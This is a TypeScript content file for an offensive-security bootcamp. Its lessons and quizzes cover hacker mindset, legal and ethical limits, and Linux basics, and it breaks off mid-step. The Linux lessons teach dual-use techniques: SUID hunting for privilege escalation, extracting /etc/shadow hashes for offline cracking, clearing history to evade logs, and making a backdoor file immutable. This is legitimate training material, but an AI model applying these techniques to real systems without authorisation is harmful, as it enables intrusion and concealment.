// Content-only file: no API calls; safeParse is not needed.
/**
 * HACKER PROTOCOL BOOTCAMP — FULL CONFIG (structure + step content)
 * =================================================================
 * For nav/layout components that only need phase/room metadata,
 * import from './bootcampStructure' instead to avoid shipping
 * ~4000 lines of step content.
 */

export type { BootcampStep, BootcampRoom, BootcampPhase, BootcampConfig } from './bootcampStructure';
export { PHASE_COLORS } from './bootcampStructure';

// ── Config ────────────────────────────────────────────────────────────────────
import type { BootcampConfig } from './bootcampStructure';
import { PHASE_COLORS } from './bootcampStructure';

export const BOOTCAMP_CONFIG: BootcampConfig = {
  id: 'hpb',
  title: 'Hacker Protocol Bootcamp',
  phases: [

    // ── PHASE 1: HACKER MINDSET (moduleId: 1, 3 rooms) ──────────────────────
    {
      id: 'phase1',
      title: 'Hacker Mindset',
      codename: 'PHASE 1',
      color: PHASE_COLORS.phase1,
      rooms: [
        {
          id: 'room1',
          title: 'Introduction to Offensive Security',
          overview:
            'Offensive security is the practice of thinking and acting like an attacker: with permission, to find weaknesses before real adversaries do. This room explains what the field is, why it exists, and how QYVORA fits into it.',
          estimatedMinutes: 20,
          steps: [
            {
              title: 'What Is Offensive Security?',
              instruction:
                `Valkyrie: "Welcome. At QYVORA, we test security by attacking systems before real hackers do. This is called offensive security.

We simulate real-world attacks to find security bugs. Once we find them, organisations can patch them.

**Core Fields:**
- **Penetration Testing** - Finding security bugs in an application or network.
- **Red Teaming** - Simulating a full attack on a company to test their response times.
- **Bug Bounties** - Finding bugs independently for cash rewards.
- **Vulnerability Research** - Finding new bugs in system code.

*Task:* Write down the difference between offensive (attacking) and defensive (protecting) security in your own words."`,
              image: 'step-01.webp',
              quiz: [
                {
                  id: 'bcq-1',
                  question: 'What is the core difference between offensive and defensive security?',
                  options: [
                    'Offensive security attacks systems (with permission) to find flaws before real attackers; defensive security protects systems',
                    'Offensive security is always illegal; defensive security is always legal',
                    'Offensive security only involves physical attacks; defensive security is purely digital',
                    'There is no difference; they are the same role',
                  ],
                  correctIndex: 0,
                  explanation: 'Offensive security simulates attacks to find weaknesses, while defensive security protects against them.',
                },
                {
                  id: 'bcq-2',
                  question: 'Which of the following is an offensive security field that simulates a full attack on a company to test its response times?',
                  options: [
                    'Bug Bounties',
                    'Red Teaming',
                    'Security Logging',
                    'Patch Management',
                  ],
                  correctIndex: 1,
                  explanation: "Red teaming simulates a full attack to test an organisation's detection and response.",
                },
              ],
            },
            {
              title: 'The QYVORA Operating Model',
              instruction:
                `Valkyrie: "QYVORA operates on three simple pillars:

**Pillar 1 — Education** — Learning the technical skills in this bootcamp.
**Pillar 2 — Execution** — Applying your skills in real challenges and live exercises.
**Pillar 3 — Community** — Sharing findings and working with other students.

*Task:* Write down one specific skill you want to learn in this bootcamp over the next month."`,
              image: 'step-02.webp',
              quiz: [
                {
                  id: 'bcq-3',
                  question: 'What are the three pillars QYVORA operates on?',
                  options: [
                    'Education, Execution, Community',
                    'Hacking, Cracking, Pentesting',
                    'Linux, Windows, Cloud',
                    'Tools, Scripts, Payloads',
                  ],
                  correctIndex: 0,
                  explanation: 'QYVORA runs on Education (skills), Execution (applying them), and Community (sharing findings).',
                },
                {
                  id: 'bcq-4',
                  question: 'Pillar 1, Education, is best described as:',
                  options: [
                    'Learning the technical skills taught in the bootcamp',
                    'Getting paid for finding bugs',
                    'Defending networks 24/7',
                    'Writing pentest reports for clients',
                  ],
                  correctIndex: 0,
                  explanation: 'Education is the pillar covering the technical skills you learn in this bootcamp.',
                },
              ],
            },
            {
              title: 'Career Paths in Offensive Security',
              instruction:
                `Valkyrie: "Here are the main job roles in this field:

- **Penetration Tester** - Tests apps and networks, then writes reports to help fix bugs.
- **Red Team Operator** - Simulates real cyber attackers using stealth and custom tools.
- **Bug Bounty Hunter** - Finds bugs on public websites for direct payments.
- **Security Researcher** - Analyzes code to discover brand new exploits.

*Task:* Rank these jobs from most to least interesting to you."`,
              image: 'step-03.webp',
              quiz: [
                {
                  id: 'bcq-5',
                  question: 'Which role simulates real cyber attackers using stealth and custom tools?',
                  options: [
                    'Penetration Tester',
                    'Red Team Operator',
                    'Security Researcher',
                    'System Administrator',
                  ],
                  correctIndex: 1,
                  explanation: 'A red team operator simulates real attackers using stealth and custom tools.',
                },
                {
                  id: 'bcq-6',
                  question: 'A professional who analyzes code to discover brand new exploits is a:',
                  options: [
                    'Bug Bounty Hunter',
                    'Security Researcher',
                    'Red Team Operator',
                    'Defensive Analyst',
                  ],
                  correctIndex: 1,
                  explanation: 'Security researchers analyze code to discover brand new exploits.',
                },
              ],
            },
          ],
        },
        {
          id: 'room2',
          title: 'The Hacker Mindset',
          overview:
            'The most important tool you will ever develop is not a piece of software. It is how you think. This room breaks down the cognitive traits that separate effective operators from people who just run tools.',
          estimatedMinutes: 18,
          steps: [
            {
              title: 'The Three Core Traits',
              instruction:
                `Valkyrie: "To be a successful operator, you need three key habits:

1. **Curiosity** - Always ask how a system works under the hood. When you see a login box, ask what happens if you input unexpected data.
2. **Persistence** - Most attacks fail the first time. You must be willing to try different methods until you succeed.
3. **Lateral Thinking** - Solve problems from unexpected angles. If the front gate is locked, look for a side window.

*Task:* Write down a quick example of using lateral thinking in daily life."`,
              image: 'step-01.webp',
              quiz: [
                {
                  id: 'bcq-7',
                  question: 'Which trait involves asking how a system works under the hood, e.g. wondering what happens when you input unexpected data into a login box?',
                  options: [
                    'Curiosity',
                    'Persistence',
                    'Lateral Thinking',
                    'Aggression',
                  ],
                  correctIndex: 0,
                  explanation: 'Curiosity means always asking how a system works under the hood.',
                },
                {
                  id: 'bcq-8',
                  question: 'If the front gate is locked, a hacker looks for a side window. This demonstrates:',
                  options: [
                    'Curiosity',
                    'Persistence',
                    'Lateral Thinking',
                    'Brute Force',
                  ],
                  correctIndex: 2,
                  explanation: 'Solving problems from unexpected angles is lateral thinking.',
                },
              ],
            },
            {
              title: 'Applying the Mindset',
              instruction:
                `Valkyrie: "You can practice this mindset on any object around you. Pick something nearby (like a door lock or a coffee machine) and answer these questions:

1. What is the system designed to do?
2. What assumptions did the designer make?
3. How could you abuse or misuse it?
4. What inputs does it accept without checking?

*Task:* Write down your answers for the object you chose."`,
              image: 'step-02.webp',
              quiz: [
                {
                  id: 'bcq-9',
                  question: 'Which of the following questions is NOT part of the mindset practice described in the step?',
                  options: [
                    'What is the system designed to do?',
                    'What assumptions did the designer make?',
                    'How many gigabytes of RAM does the machine have?',
                    'What inputs does it accept without checking?',
                  ],
                  correctIndex: 2,
                  explanation: 'The drill asks what the system does, designer assumptions, how to abuse it, and unchecked inputs.',
                },
                {
                  id: 'bcq-10',
                  question: 'The mindset drill trains you to think about a door lock or coffee machine by asking how you could:',
                  options: [
                    'Use it only as the creator intended',
                    'Abuse or misuse it',
                    'Decorate it',
                    'Speed up its CPU',
                  ],
                  correctIndex: 1,
                  explanation: 'The drill asks how you could abuse or misuse the object to spot weak assumptions.',
                },
              ],
            },
            {
              title: 'Tools vs. Understanding',
              instruction:
                `Valkyrie: "There is a difference between running a tool and understanding how it works.

- **Tool Runners** - Just download scripts and run them. If the script fails, they cannot fix it.
- **Operators** - Understand the underlying bug. They can write custom scripts and adapt when tools fail.

**Our goal is to make you an operator.**

*Task:* Assess yourself honestly. Are you a tool runner or an operator? What do you need to learn next?"`,
              image: 'step-03.webp',
              quiz: [
                {
                  id: 'bcq-11',
                  question: "What separates an 'Operator' from a 'Tool Runner'?",
                  options: [
                    'Operators just download and run scripts',
                    'Operators understand the underlying bug and adapt when tools fail',
                    'Operators never use scripts',
                    'Tool Runners write custom exploits from scratch',
                  ],
                  correctIndex: 1,
                  explanation: 'Operators understand the underlying bug and can adapt when tools fail.',
                },
                {
                  id: 'bcq-12',
                  question: "A 'Tool Runner' who faces a failing script will likely be unable to:",
                  options: [
                    'Run it again verbatim',
                    "Fix or adapt the script because they don't understand the bug",
                    'Download more scripts',
                    'Retry the same command',
                  ],
                  correctIndex: 1,
                  explanation: "Tool runners can't fix failing scripts because they lack understanding of the underlying bug.",
                },
              ],
            },
          ],
        },
        {
          id: 'room3',
          title: 'Ethics & Legal Boundaries',
          overview:
            'Operating without authorisation is a criminal offence in every jurisdiction. This room covers the legal framework, the concept of scope, and responsible disclosure: the non-negotiable foundations of professional offensive security.',
          estimatedMinutes: 22,
          steps: [
            {
              title: 'The Legal Framework',
              instruction:
                `Valkyrie: "Unauthorized access to any computer system is illegal. The line between security testing and criminal hacking is simple: **written permission**.

Major computer crime laws:
- **United Kingdom** - Computer Misuse Act 1990.
- **United States** - Computer Fraud and Abuse Act (CFAA).
- **European Union** - Directive 2013/40/EU.

*Task:* Write down the name of the cyber crime law in your country."`,
              image: 'step-01.webp',
              quiz: [
                {
                  id: 'bcq-13',
                  question: 'Which UK law criminalizes unauthorized access to computer systems?',
                  options: [
                    'Computer Misuse Act 1990',
                    'Computer Fraud and Abuse Act',
                    'Directive 2013/40/EU',
                    'Data Protection Act',
                  ],
                  correctIndex: 0,
                  explanation: 'The UK Computer Misuse Act 1990 is the relevant cyber crime law.',
                },
                {
                  id: 'bcq-14',
                  question: 'The single factor that separates security testing from criminal hacking is:',
                  options: [
                    "The hacker's skill level",
                    'Written permission',
                    'Using free tools',
                    'Working at night',
                  ],
                  correctIndex: 1,
                  explanation: 'Written permission is the line between legitimate testing and criminal hacking.',
                },
              ],
            },
            {
              title: 'Scope and Authorisation',
              instruction:
                `Valkyrie: "In a professional security test, the **Scope** defines exactly what you are allowed to attack.

A scope document lists:
- **In-Scope Targets** - The domains and IP addresses you can test.
- **Out-of-Scope Targets** - Systems you must not touch.
- **Allowed Methods** - What attacks you are permitted to use.
- **Testing Times** - The exact dates and hours for the test.

*Task:* What would you do if you found a bug on a system that is out-of-scope? (Hint: Do not exploit it)."`,
              image: 'step-02.webp',
              quiz: [
                {
                  id: 'bcq-15',
                  question: 'What does the Scope document define before a security test?',
                  options: [
                    'Exactly what you are allowed to attack and how',
                    "The hacker's hourly rate",
                    'The colour of the pentest report',
                    'Which coffee machine to use',
                  ],
                  correctIndex: 0,
                  explanation: 'The scope defines in-scope targets, out-of-scope targets, allowed methods, and testing times.',
                },
                {
                  id: 'bcq-16',
                  question: 'If you find a bug on a system that is out-of-scope, you should:',
                  options: [
                    'Exploit it fully and take screenshots',
                    'Report it and NOT exploit it, then stop testing that system',
                    'Ignore it completely forever',
                    'Share it on a public forum immediately',
                  ],
                  correctIndex: 1,
                  explanation: 'Do not exploit out-of-scope systems; report the issue within authorised rules.',
                },
              ],
            },
            {
              title: 'Responsible Disclosure',
              instruction:
                `Valkyrie: "When you find a security bug in public software, follow **Responsible Disclosure**:

1. **Report** the bug privately to the vendor.
2. **Wait** 90 days for them to create a patch.
3. **Publish** your findings only after the patch is released.

This protects users from being attacked before the bug is fixed.

*Task:* Summarize the steps of reporting a bug privately."`,
              image: 'step-03.webp',
              quiz: [
                {
                  id: 'bcq-17',
                  question: 'What is the correct order for Responsible Disclosure?',
                  options: [
                    'Publish immediately, then patch',
                    'Report privately to the vendor, wait ~90 days for a patch, publish after the patch',
                    'Sell the bug to the highest bidder',
                    'Tweet about it before patching',
                  ],
                  correctIndex: 1,
                  explanation: 'Report privately, wait for a patch, then publish only after the patch is released.',
                },
                {
                  id: 'bcq-18',
                  question: 'Why does Responsible Disclosure protect users?',
                  options: [
                    'It prevents attackers from exploiting the bug before it is fixed',
                    'It keeps vulnerabilities secret forever',
                    'It makes the bug more valuable',
                    'It shortens the patch window dramatically',
                  ],
                  correctIndex: 0,
                  explanation: "Waiting for a patch prevents attackers from abusing the bug before it's fixed.",
                },
              ],
            },
          ],
        },
      ],
    },

    // ── PHASE 2: LINUX FOUNDATIONS (moduleId: 2, 4 rooms) ───────────────────
    {
      id: 'phase2',
      title: 'Linux Foundations',
      codename: 'PHASE 2',
      color: PHASE_COLORS.phase2,
      rooms: [
        {
          id: 'room1',
          title: 'Linux Basics & Navigation',
          overview:
            "To become an Qyvora Hacker, you must first master the environment where we live: the Linux terminal. This isn't just about typing commands; it's about learning the language of the machine. In this room, you will transition from a curious observer to a skilled operator, building the 'muscle memory' required for high-stakes engagements.",
          estimatedMinutes: 35,
          steps: [
            {
              title: 'The Qyvora Command Center',
              instruction:
                `The terminal is your cockpit. Every Qyvora Hacker starts here, learning to interact with the system without the crutches of a GUI. As you train like a hacker, you'll realize that the terminal provides a level of precision and speed that point-and-click interfaces can never match.

**1. Environmental Awareness:**
Before doing anything, you need to know what kind of environment you've just landed in.
\`\`\`bash
# Identify the OS and Kernel version (Essential for finding exploits)
uname -a

# Check the system hostname
hostname

# See who else is currently logged in
users
\`\`\`

**2. History and Efficiency:**
A professional operator never types the same long command twice. Use these to move faster.
\`\`\`bash
# Search your command history (Use Ctrl+R for a live search!)
history | tail -n 20

# Create an 'alias' to save time on common Qyvora tasks
alias ll='ls -lah --color=auto'

# Clear your tracks (visually) when the screen gets messy
clear
\`\`\`

**3. The Global Directory Structure:**
Linux is organized like a giant tree. As an Qyvora Hacker, you should know exactly where the 'prizes' are hidden.
- \`/root\` - The ultimate goal. The home of the system administrator.
- \`/home\` - Where the users live. A goldmine for personal files and SSH keys.
- \`/var/log\`: The 'Black Box.' This records everything that happens. A smart hacker knows how to read these, and how to stay out of them.
- \`/proc\` - A virtual filesystem that shows every running process as a folder.

**4. Navigating the Root:**
\`\`\`bash
# See the root of the entire system
ls -F /

# Check your current path (Where am I in the target environment?)
pwd

# List files with human-readable sizes (K, M, G)
ls -lh
\`\`\`

**5. Shell Identity & Variables:**
Your shell has its own settings and variables that define how it behaves.
\`\`\`bash
# See your current 'Path' (Where Linux looks for programs)
echo $PATH

# See which shell you are currently using
echo $SHELL

# Set a temporary variable for your current target
export TARGET="<target_ip>"
echo "Current Target: $TARGET"
\`\`\`

**6. Mastering the Manual:**
Never guess. The answers are usually built into the system.
\`\`\`bash
# Read the manual for the 'find' command
man find

# Get a one-line description of what a command does
whatis grep

# Search the manuals for a keyword like "network"
apropos network
\`\`\`

*Training Task:* Use \`export\` to set a variable named \`CODENAME\` to your hacker handle. Then use \`echo\` to print it. Congratulations, you've just taken your first step in the Qyvora training program.`,
              image: 'step-01.webp',
              quiz: [
                {
                  id: 'bcq-19',
                  question: 'Which command displays the operating system and kernel version?',
                  options: [
                    'hostname',
                    'uname -a',
                    'users',
                    'clear',
                  ],
                  correctIndex: 1,
                  explanation: 'uname -a prints the OS and kernel version used to find exploits.',
                },
                {
                  id: 'bcq-20',
                  question: "Which directory is described as the 'Black Box' that records everything that happens?",
                  options: [
                    '/root',
                    '/home',
                    '/var/log',
                    '/proc',
                  ],
                  correctIndex: 2,
                  explanation: "/var/log is the 'black box' that records everything on the system.",
                },
              ],
            },
            {
              title: 'Navigation & Advanced File Searching',
              instruction:
                `In a real-world engagement, you won't always have a map. You need to be able to jump between directories and locate sensitive data in seconds. To train like a hacker is to be fast and invisible.

**1. Teleportation Shortcuts:**
Move across the Qyvora environment without breaking your flow.
\`\`\`bash
# Jump to the previous directory you were in
cd -

# Go 'Up' two levels at once
cd ../..

# Return to your home base immediately
cd ~
\`\`\`

**2. Using the Directory Stack:**
Intermediate hackers use the 'stack' to remember where they were.
\`\`\`bash
# 'Push' a directory onto the stack (Move there and remember where you were)
pushd /var/log

# 'Pop' back to your original location
popd
\`\`\`

**3. The Power of 'Find':**
Finding a specific file in a sea of data is a core Qyvora skill.
\`\`\`bash
# Find files modified in the last 10 minutes (Spot active logs!)
find /var/log -mmin -10 2>/dev/null

# Find files larger than 100MB (Look for database backups)
find / -size +100M -type f 2>/dev/null

# Find files owned by a specific user
find /home -user "hacker_trainee" 2>/dev/null
\`\`\`

**4. Locating Assets Instantly:**
While \`find\` searches the disk, \`locate\` searches a pre-built database. It's much faster but needs to be updated.
\`\`\`bash
# Update the locate database (Requires sudo)
sudo updatedb

# Search for any file with 'secret' in the name
locate secret.txt
\`\`\`

**5. Creating Your Own Workspace:**
\`\`\`bash
# Create a nested directory structure for your engagement
mkdir -p ./qyvora/recon/targets

# Create a symlink (a shortcut) to a deep directory
ln -s /var/www/html/uploads/images ./my_shortcut
\`\`\`

**6. Safe File Deletion:**
As an Qyvora Hacker, you leave no trace.
\`\`\`bash
# Delete a file permanently
rm target_evidence.log

# Delete an entire folder and its contents recursively
rm -rf ./tmp_recon_data
\`\`\`

*Hacker Challenge:* Navigate to \`/tmp\`, create a folder named \`hs_workspace\`, jump inside, and then use \`cd -\` to return to your previous location. How many commands did it take?`,
              image: 'step-02.webp',
              quiz: [
                {
                  id: 'bcq-21',
                  question: 'Which command returns you to the previous directory you were in?',
                  options: [
                    'cd ~',
                    'cd ..',
                    'cd -',
                    'cd ../..',
                  ],
                  correctIndex: 2,
                  explanation: 'cd - jumps to the previous directory.',
                },
                {
                  id: 'bcq-22',
                  question: 'Which command finds files modified in the last 10 minutes (useful for spotting active logs)?',
                  options: [
                    'find /var/log -mmin -10',
                    'locate log',
                    'ls -l /var/log',
                    'head /var/log',
                  ],
                  correctIndex: 0,
                  explanation: 'find with -mmin -10 finds files modified within the last 10 minutes.',
                },
              ],
            },
            {
              title: 'Permissions & Privilege Context',
              instruction:
                `To become a hacker, you must understand the walls that try to keep you out. In Linux, permissions are the difference between being a guest and being the owner.

**1. The Permission String Decoded:**
When you run \`ls -l\`, you see something like \`-rwxr-xr-x\`.
- **r (4)**: Read access.
- **w (2)**: Write/Modify access.
- **x (1)**: Execute (run) access.

**2. Checking for Weak Points:**
Qyvora Hackers look for "World Writable" files: these are misconfigurations that allow anyone to change sensitive data.
\`\`\`bash
# Find files that EVERYONE can write to (A huge security hole!)
find / -perm -o+w -type f 2>/dev/null

# Find directories that are world-writable (Perfect for hiding your tools)
find / -perm -o+w -type d 2>/dev/null
\`\`\`

**3. SUID & SGID: The Holy Grail:**
These special permissions allow a file to run with the privileges of the OWNER (usually root), regardless of who starts it.
\`\`\`bash
# Find SUID binaries (The primary path to becoming root)
find / -perm -4000 -type f 2>/dev/null

# Find SGID binaries (Run with group privileges)
find / -perm -2000 -type f 2>/dev/null
\`\`\`

**4. Advanced Ownership Checks:**
Sometimes a group has more power than the individual user.
\`\`\`bash
# See which groups have access to a specific sensitive file
ls -l /etc/shadow

# See all files owned by the 'shadow' group
find / -group shadow 2>/dev/null
\`\`\`

**5. Access Control Lists (ACLs):**
Modern Linux uses ACLs for even more specific permissions.
\`\`\`bash
# See detailed permissions for a file (including hidden ACLs)
getfacl secret_plan.txt

# Check the 'default' permissions for new files you create
umask
\`\`\`

**6. Identity Manipulation (The basics of moving laterally):**
\`\`\`bash
# Switch to another user's identity (if you have their password)
su - trainee_02

# Run a single command as another user
su trainee_02 -c "ls /home/trainee_02"
\`\`\`

*Pro Tip:* If you find an SUID file owned by root, check it against **GTFOBins**. If it's on the list, you are seconds away from full system control.`,
              image: 'step-03.webp',
              quiz: [
                {
                  id: 'bcq-23',
                  question: "In the permission string -rwxr-xr-x, what does the 'x' stand for?",
                  options: [
                    'Execute (run) access',
                    'X-Ray mode',
                    'Extra permissions',
                    'Export the file',
                  ],
                  correctIndex: 0,
                  explanation: 'x grants execute (run) permission; its octal value is 1.',
                },
                {
                  id: 'bcq-24',
                  question: 'Which special permission allows a file to run with the privileges of its owner (usually root) regardless of who starts it?',
                  options: [
                    'Sticky bit',
                    'SUID',
                    'ACL',
                    'Umask',
                  ],
                  correctIndex: 1,
                  explanation: "SUID allows a file to run with the owner's privileges, a common privilege escalation path.",
                },
              ],
            },
            {
              title: 'Reading, Filtering & Data Extraction',
              instruction:
                `The true skill of an Qyvora Hacker is finding the 'signal' in the 'noise.' Servers generate millions of lines of logs; your job is to extract the few lines that contain passwords, usernames, or vulnerabilities.

**1. The Basic Readers:**
\`\`\`bash
# View the start of a file (check for headers)
head -n 20 /var/log/auth.log

# Monitor a log file in real-time (Watch users log in!)
tail -f /var/log/auth.log

# View a file with line numbers (Essential for reporting)
cat -n target_config.php
\`\`\`

**2. Intermediate Grep Techniques:**
\`\`\`bash
# Search for 'password' but ignore the case (find PASSWORD, Password, etc.)
grep -i "password" /etc/ 2>/dev/null

# Show 3 lines of 'Context' before and after a match
grep -C 3 "error" /var/log/syslog

# Count how many times a word appears
grep -c "failed" /var/log/auth.log
\`\`\`

**3. Using 'Cut' and 'Sort' to Clean Data:**
Clean data is easier to analyze. Use these to format your recon.
\`\`\`bash
# Extract just the usernames from /etc/passwd (the first field)
cut -d ":" -f 1 /etc/passwd

# Sort a list and remove duplicates (Great for building unique user lists)
cat discovered_emails.txt | sort -u > unique_emails.txt
\`\`\`

**4. Awk: The Secret Weapon:**
Awk is a mini-language for processing columns of data.
\`\`\`bash
# Print the 1st and 3rd columns of a file
ls -l | awk '{print $1, $9}'

# Find processes running as root using awk
ps aux | awk '$1 == "root" {print $11}'
\`\`\`

**5. Sed: The Stream Editor:**
Use Sed to modify text on the fly without opening an editor.
\`\`\`bash
# Replace 'vulnerable' with 'SECURED' in the output (Don't worry, it doesn't change the file)
cat report.txt | sed 's/vulnerable/SECURED/g'

# Delete the first line of a file in the output
cat data.csv | sed '1d'
\`\`\`

**6. Combining Everything (The Pipeline):**
This is where you become a true Qyvora Hacker.
\`\`\`bash
# Find the top 5 most common IP addresses in your logs
cat /var/log/access.log | cut -d " " -f 1 | sort | uniq -c | sort -nr | head -n 5
\`\`\`

*Experiment:* Try running \`history | awk '{print $2}' | sort | uniq -c | sort -nr | head -n 5\`. This will show you your top 5 most used commands. What does it reveal about your training habits?`,
              image: 'step-04.webp',
              quiz: [
                {
                  id: 'bcq-25',
                  question: 'Which command monitors a log file in real-time to watch users log in?',
                  options: [
                    'head -n 20 /var/log/auth.log',
                    'tail -f /var/log/auth.log',
                    'cat -n auth.log',
                    'grep -c auth.log',
                  ],
                  correctIndex: 1,
                  explanation: 'tail -f streams new lines of a log as they are written.',
                },
                {
                  id: 'bcq-26',
                  question: "Which command counts how many times the word 'failed' appears in a file?",
                  options: [
                    "grep -C 3 'failed' file",
                    "grep -c 'failed' file",
                    "grep -i 'failed' file",
                    'sort -u file',
                  ],
                  correctIndex: 1,
                  explanation: 'grep -c counts the number of matching lines.',
                },
              ],
            },
          ],
        },
        {
          id: 'room2',
          title: 'Users, Groups & Permissions',
          overview:
            "Identity is the cornerstone of security. In this room, you'll learn how Linux identifies who is a friend and who is a potential intruder. By mastering user accounts, shadow files, and privilege escalation pathways, you will learn to navigate the Qyvora network like a ghost in the machine.",
          estimatedMinutes: 30,
          steps: [
            {
              title: 'Hacker Identity & Footprint',
              instruction:
                `Every action you take leaves a footprint. To become a hacker, you must understand exactly how the system sees you. Your UID, GID, and group memberships are your 'DNA' in the Linux world.

**1. Verifying Your Credentials:**
\`\`\`bash
# See your detailed identity (UID, GID, Groups)
id

# Just your username (Who am I right now?)
whoami

# See all groups available on the system
cat /etc/group | cut -d ":" -f 1
\`\`\`

**2. Tracking System Usage:**
Professional operators monitor who else is on the system to avoid detection.
\`\`\`bash
# Who is logged in and what are they doing?
w

# See the last 10 login events (Check for unusual activity)
last -n 10

# See when the last person logged in to each account
lastlog | grep -v "Never logged in"
\`\`\`

**3. Environment Variables (The Hidden Profile):**
Your identity isn't just a name; it's a set of variables that follow you.
\`\`\`bash
# See all your current environment variables
env

# See where your bash history is being saved (and how many lines)
echo $HISTFILE
echo $HISTSIZE

# Clear your current session history so it isn't saved on exit
history -c
\`\`\`

**4. Advanced User Enumeration:**
\`\`\`bash
# List all users with a UID of 0 (Root or root-equivalent accounts)
awk -F: '$3 == 0 {print $1}' /etc/passwd

# Find all users who have an interactive shell (Potential targets)
grep -E "sh$|bash$" /etc/passwd
\`\`\`

**5. System Uptime & Load:**
Knowing how long a system has been up can tell you if it's been recently patched.
\`\`\`bash
# Check how long the Qyvora target has been running
uptime

# See the system's 'ID' in the kernel's eyes
cat /proc/version
\`\`\`

**6. User Defaults & Creation (Intermediate):**
\`\`\`bash
# See the default settings for new users (Important for post-exploitation)
useradd -D

# Check when a user's password was last changed
sudo chage -l $(whoami)
\`\`\`

*Identity Check:* Run \`id\`. If you see \`uid=0\`, you have achieved total control. If not, your Qyvora training continues. How many groups are you currently a member of?`,
              image: 'step-01.webp',
              quiz: [
                {
                  id: 'bcq-27',
                  question: 'Which command shows your detailed identity including UID, GID, and groups?',
                  options: [
                    'whoami',
                    'id',
                    'w',
                    'last',
                  ],
                  correctIndex: 1,
                  explanation: 'id prints your UID, GID, and group memberships.',
                },
                {
                  id: 'bcq-28',
                  question: "What does awk -F: '$3 == 0 {print $1}' /etc/passwd do?",
                  options: [
                    'Lists all users whose UID is 0 (root-equivalent accounts)',
                    'Lists all passwords',
                    'Counts the users',
                    'Finds users with shells',
                  ],
                  correctIndex: 0,
                  explanation: 'It enumerates accounts with UID 0, i.e. root or root-equivalent.',
                },
              ],
            },
            {
              title: 'The Vault: Passwd & Shadow Files',
              instruction:
                `The authentication system of Linux is built on two primary files. To train like a hacker is to understand how to read these files and extract the cryptographic hashes that protect the system's keys.

**1. The Public Directory (/etc/passwd):**
This file is readable by everyone. It's a map of every account on the target.
\`\`\`bash
# Count how many accounts exist on this target
wc -l /etc/passwd

# Find accounts that don't have a password set (Very rare but high value)
awk -F: '($2 == "") {print $1}' /etc/passwd
\`\`\`

**2. The Cryptographic Vault (/etc/shadow):**
This file is restricted to root. It contains the salted hashes of every user's password.
\`\`\`bash
# View the hash for your current user (Requires sudo)
sudo grep $(whoami) /etc/shadow

# Identify the hashing algorithm used ($6$ = SHA-512)
sudo head -n 1 /etc/shadow | cut -d "$" -f 2
\`\`\`

**3. Database Interrogation (getent):**
Instead of just reading files, use \`getent\` to query the system's databases.
\`\`\`bash
# Get the passwd entry for the 'root' user
getent passwd root

# Get all members of the 'sudo' group
getent group sudo
\`\`\`

**4. Sudoers Configuration:**
The \`/etc/sudoers\` file defines who can become root. It's the most sensitive file on the system.
\`\`\`bash
# Check the syntax of the sudoers file without opening it
sudo visudo -c

# See which users have been explicitly granted sudo rights
sudo grep -v "#" /etc/sudoers | grep "ALL"
\`\`\`

**5. Shell Access Controls:**
\`\`\`bash
# See which shells are 'legal' on this system
cat /etc/shells

# Change your own default shell (Use with caution!)
chsh -s /bin/zsh
\`\`\`

**6. Automated Account Auditing:**
\`\`\`bash
# Find all accounts with 'nologin' (Service accounts)
grep "nologin" /etc/passwd | cut -d ":" -f 1

# List accounts that HAVE a home directory but NO shell
awk -F: '$6 ~ /\\/home/ && $7 ~ /nologin/ {print $1}' /etc/passwd
\`\`\`

*Qyvora Insight:* In the \`shadow\` file, the string between the first and second \`$\` is the salt. A hacker uses this salt along with the hash to perform 'Brute Force' or 'Dictionary' attacks offline.`,
              image: 'step-02.webp',
              quiz: [
                {
                  id: 'bcq-29',
                  question: 'Which file contains the salted password hashes of every user and is restricted to root?',
                  options: [
                    '/etc/passwd',
                    '/etc/shadow',
                    '/etc/group',
                    '/etc/sudoers',
                  ],
                  correctIndex: 1,
                  explanation: '/etc/shadow stores salted password hashes and is readable only by root.',
                },
                {
                  id: 'bcq-30',
                  question: "In the shadow file, what does the string between the first and second '$' represent?",
                  options: [
                    'The encryption cost',
                    'The salt',
                    'The username',
                    'The password history',
                  ],
                  correctIndex: 1,
                  explanation: 'The salt is stored between the first and second $ and is used for offline brute force or dictionary attacks.',
                },
              ],
            },
            {
              title: 'Advanced Permissions Manipulation',
              instruction:
                `To become an Qyvora Hacker, you must learn to manipulate the environment to suit your needs. Whether it's locking down your tools or creating a back-door, \`chmod\` and \`chown\` are your primary instruments.

**1. The Octal vs Symbolic Mastery:**
\`\`\`bash
# Octal: Set Read/Write/Execute for owner, nothing for others
chmod 700 secret_script.sh

# Symbolic: Remove 'Write' and 'Execute' from 'Group' and 'Others'
chmod go-wx public_file.txt
\`\`\`

**2. Recursive Ownership Changes:**
\`\`\`bash
# Change the owner of an entire folder and everything inside it
sudo chown -R $(whoami):$(whoami) ./qyvora_tools

# Use a 'Reference' file to set permissions (Match the target's look!)
chmod --reference=/etc/passwd my_fake_passwd
\`\`\`

**3. Special Bit Manipulation:**
Beyond R, W, and X, there are special bits that Qyvora Hackers look for.
\`\`\`bash
# Set the SUID bit (File runs as the owner)
chmod u+s malicious_binary

# Set the 'Sticky Bit' on a folder (Only owners can delete their files)
chmod +t /tmp/my_shared_folder
\`\`\`

**4. Immutable Files (The ultimate defense):**
Some files can be made 'immutable,' meaning even root cannot delete them without removing the attribute first.
\`\`\`bash
# See special attributes on a file
lsattr sensitive_config.php

# Make a file immutable (Requires root)
sudo chattr +i important_backdoor.php
\`\`\`

**5. Advanced Umask and Defaults:**
\`\`\`bash
# See your current umask in symbolic form
umask -S

# Set umask so new files are only readable by you
umask 077
\`\`\`

**6. Group Management (Moving Laterally):**
\`\`\`bash
# Create a new group for your Qyvora team
sudo groupadd hs_redteam

# Add a user to a group without removing them from others
sudo usermod -aG sudo trainee_01
\`\`\`

*Challenge:* Create a file, set its permissions to \`000\`, and then try to delete it as a normal user. Does Linux let you delete a file you can't even read?`,
              image: 'step-03.webp',
              quiz: [
                {
                  id: 'bcq-31',
                  question: 'Which command sets a file to Read/Write/Execute for the owner and nothing for others?',
                  options: [
                    'chmod 700 file',
                    'chmod go-wx file',
                    'chmod u+s file',
                    'chmod +t file',
                  ],
                  correctIndex: 0,
                  explanation: 'chmod 700 grants full access to the owner only.',
                },
                {
                  id: 'bcq-32',
                  question: 'What does chattr +i do to a file?',
                  options: [
                    'Makes it executable by everyone',
                    'Makes the file immutable so even root cannot delete it without removing the attribute',
                    'Changes its owner to root',
                    'Sets the sticky bit',
                  ],
                  correctIndex: 1,
                  explanation: 'chattr +i makes a file immutable; even root must remove the attribute to delete it.',
                },
              ],
            },
            {
              title: 'Sudo: The Path to Absolute Control',
              instruction:
